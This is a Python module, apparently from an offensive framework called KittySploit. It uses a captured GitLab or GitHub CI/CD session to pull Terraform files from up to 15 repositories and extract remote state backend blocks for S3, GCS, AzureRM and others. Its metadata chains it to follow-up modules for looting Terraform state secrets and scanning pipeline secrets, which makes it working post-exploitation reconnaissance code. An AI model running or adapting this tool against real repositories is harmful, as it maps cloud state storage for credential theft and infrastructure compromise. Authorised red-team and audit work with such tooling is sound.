#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Find Terraform backend configuration in CI repositories and pipeline files."""

from __future__ import annotations

import re
from typing import Any, Dict, List

from kittysploit import *
from lib.protocols.cicd.cicd_session_mixin import CicdSecretsMixin
from lib.protocols.cicd.client import GitlabApiClient, GithubApiClient

_BACKEND_RE = re.compile(
    r'backend\s+"(s3|azurerm|gcs|remote|kubernetes)"\s*\{([^}]{0,1200})\}',
    re.IGNORECASE | re.DOTALL,
)
_TF_PATHS = (
    "main.tf",
    "backend.tf",
    "terraform/main.tf",
    "infra/main.tf",
    ".terraform.lock.hcl",
    "terraform.tfvars",
)


class Module(Post, CicdSecretsMixin):
    __info__ = {
        "name": "CI/CD Terraform Backend Discover",
        "description": (
            "Pull Terraform files from GitLab/GitHub projects reachable from a cicd session "
            "and extract remote backend blocks (S3, GCS, AzureRM, etc.)."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.CICD,
        "tags": ["cicd", "terraform", "iac", "gather"],
        "agent": {
            "risk": "active",
            "approval_required": True,
            "chain": {
                "suggested_followups": [
                    "post/terraform/loot/state_secrets",
                    "post/hashicorp/gather/policy_audit",
                    "post/cicd/gather/scan_pipeline_secrets",
                ],
            },
        },
    }

    max_projects = OptInteger(15, "Projects/repos to inspect", False)

    def run(self):
        client = self.open_cicd()
        platform = self.cicd_platform
        findings: List[Dict[str, Any]] = []

        print_info("=" * 80)
        print_status(f"Terraform backend discover ({platform})")

        if platform == "gitlab" and isinstance(client, GitlabApiClient):
            projects = client.list_projects(int(self.max_projects or 15))
            for proj in projects or []:
                pid = proj.get("id")
                ref = proj.get("default_branch") or "main"
                for rel in _TF_PATHS:
                    body = client.repository_file(pid, rel, ref) if hasattr(client, "repository_file") else ""
                    if not body:
                        continue
                    findings.extend(self._parse_backend(proj.get("path_with_namespace") or str(pid), rel, body))
        elif platform == "github":
            api = client if isinstance(client, GithubApiClient) else GithubApiClient(
                client.base_url,
                token=client.token,
                verify_ssl=client.session.verify,
            )
            repos = api.list_repos(int(self.max_projects or 15))
            for repo in repos or []:
                full = repo.get("full_name") or repo.get("name") or ""
                if "/" not in full:
                    continue
                owner, name = full.split("/", 1)
                for rel in _TF_PATHS:
                    body = api.file_contents(owner, name, rel)
                    if body:
                        findings.extend(self._parse_backend(full, rel, body))
        else:
            print_warning("GitLab/GitHub cicd session recommended for repository file fetch")
            return self.module_result(success=False, error="unsupported cicd platform")

        if findings:
            print_table(
                ["Project", "File", "Backend", "Snippet"],
                [
                    (f.get("project", ""), f.get("file", ""), f.get("backend_type", ""), (f.get("snippet", "") or "")[:60])
                    for f in findings[:25]
                ],
            )
        else:
            print_info("No Terraform backend blocks matched in sampled files")

        return self.module_result(success=True, data={"backends": findings})

    @staticmethod
    def _parse_backend(project: str, path: str, body: str) -> List[Dict[str, Any]]:
        out: List[Dict[str, Any]] = []
        for match in _BACKEND_RE.finditer(body):
            out.append(
                {
                    "project": project,
                    "file": path,
                    "backend_type": match.group(1),
                    "snippet": match.group(0)[:500],
                }
            )
        return out